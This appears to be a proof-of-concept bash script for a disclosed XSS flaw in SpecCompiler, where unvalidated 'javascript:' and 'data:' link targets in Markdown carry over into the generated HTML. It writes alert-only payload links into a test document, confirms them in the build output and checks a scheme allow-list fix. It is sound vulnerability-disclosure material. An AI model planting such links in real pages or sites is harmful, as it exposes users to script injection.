#!/usr/bin/env bash
# =============================================================================
# SpecCompiler — PoC: `javascript:`/`data:` URI injection in generated links
# CWE-79 (advisory: 09-javascript-uri-injection)
#
# Link targets from the Markdown are not scheme-validated, so a `javascript:`
# link is preserved into the generated HTML and executes on click.
# Use ONLY in an authorized lab.
#
#   SPECCOMPILER_HOME=/path/SpecCompiler VENDOR=$HOME/specc-vendor bash poc.sh
# =============================================================================
set -euo pipefail

: "${SPECCOMPILER_HOME:?export SPECCOMPILER_HOME=<checkout do commit vulnerável>}"
VENDOR="${VENDOR:-$HOME/specc-vendor}"
WORK="${WORK:-$HOME/xss-jsuri-poc}"
LUA="${LUA:-lua5.4}"                      # usado só no passo 5 (opcional)
MARKER="${MARKER:-Poc-San-script}"        # marcador do alert exibido no print do script

export SPECCOMPILER_DIST="$VENDOR"
export LUA_PATH="$SPECCOMPILER_HOME/src/?.lua;$SPECCOMPILER_HOME/src/?/init.lua;$SPECCOMPILER_HOME/?.lua;$SPECCOMPILER_HOME/?/init.lua;$VENDOR/?.lua;$VENDOR/?/init.lua;$VENDOR/slaxml/?.lua;;"
export LUA_CPATH="$VENDOR/?.so;$VENDOR/?/?.so;;"

hr(){ printf '\n\033[1;36m== %s ==\033[0m\n' "$1"; }

hr "0. Revisão"
git -C "$SPECCOMPILER_HOME" rev-parse HEAD

hr "1. Projeto com link javascript:"
rm -rf "$WORK"; mkdir -p "$WORK/proj"; cd "$WORK/proj"
cat > project.yaml <<'YAML'
project:
  code: XSS
  name: javascript URI PoC
template: default
output_dir: build/
doc_files: [doc.md]
outputs:
  - format: html5
    path: www/{spec_id}.html
html5:
  standalone: true
YAML
cat > doc.md <<MD
# javascript: URI injection

Clique aqui: [link](javascript:alert('$MARKER'))

Imagem: [x](data:text/html,<script>alert('$MARKER-data')</script>)
MD
cat doc.md

hr "2. Build"
pandoc --from markdown --to json \
  --lua-filter "$SPECCOMPILER_HOME/src/filter.lua" \
  --metadata-file project.yaml project.yaml -o /dev/null || true
echo "--- log acima deve citar: Generated html5: build/www/doc.html ---"

hr "3. Evidência — href preservado com javascript:/data:"
if grep -nE 'href="javascript:|href="data:' build/www/doc.html; then
  echo ">>> CONFIRMADO: esquema não validado no HTML gerado"
else
  echo ">>> nenhum href suspeito encontrado"
fi
echo "index.html tem 'javascript:': $(grep -c "javascript:" build/www/index.html 2>/dev/null || echo 0)"

hr "4. Abrir no navegador (o payload executa no CLIQUE)"
URL="file://$WORK/proj/build/www/index.html"
echo "URL: $URL"
echo "Depois de abrir, CLIQUE no link 'link' para disparar o alert('$MARKER')."
opened=0
if [ "${NO_OPEN:-0}" = "1" ]; then
  echo "(NO_OPEN=1 — não abrindo automaticamente; abra a URL acima e clique no link)"
else
  for b in firefox chromium google-chrome xdg-open; do
    if command -v "$b" >/dev/null 2>&1; then
      echo "abrindo com: $b"
      "$b" "$URL" >/dev/null 2>&1 &
      opened=1; break
    fi
  done
  [ "$opened" = 1 ] || echo "(nenhum navegador encontrado — abra a URL acima manualmente)"
fi

hr "5. Validação da correção (allow-list de esquema)"
if [ "${SKIP_FIX:-0}" = "1" ]; then
  echo "[skip] SKIP_FIX=1 — pulando a validação da correção."
elif ! command -v "$LUA" >/dev/null 2>&1; then
  echo "[skip] '$LUA' não encontrado — instale (apt install lua5.4) ou defina \$LUA=... ."
  echo "       Passo opcional; a reprodução (passos 1–3) não depende dele."
else
"$LUA" - <<'LUA'
local ALLOWED = { http=true, https=true, mailto=true }
local function safe(target)
  if not target or target == "" then return true end
  local t = tostring(target):gsub("^%s+", "")
  if t:match("^[#/]") or t:match("^%.") then return true end
  local scheme = t:match("^([%a][%w+.-]*):")
  if not scheme then return true end
  return ALLOWED[scheme:lower()] == true
end
local cases = {
  {"https://ok", true}, {"doc.html#sec", true}, {"#sec", true}, {"/abs", true}, {"mailto:a@b", true},
  {"javascript:alert(1)", false}, {"data:text/html,<script>alert(1)</script>", false}, {"  JavaScript:alert(1)", false},
}
local p,f=0,0
for _,c in ipairs(cases) do
  local g=safe(c[1]); local ok=(g==c[2]); if ok then p=p+1 else f=f+1 end
  print(string.format('  [%s] %-48s safe=%s', ok and "PASS" or "FAIL", '"'..c[1]..'"', tostring(g)))
end
print(string.format("resultado: PASS=%d FAIL=%d", p, f))
LUA
fi

hr "Done"
echo "Evidência: $WORK/proj/build/www/doc.html  e  $WORK/proj/build/www/index.html"
echo "Cleanup:   rm -rf '$WORK'"
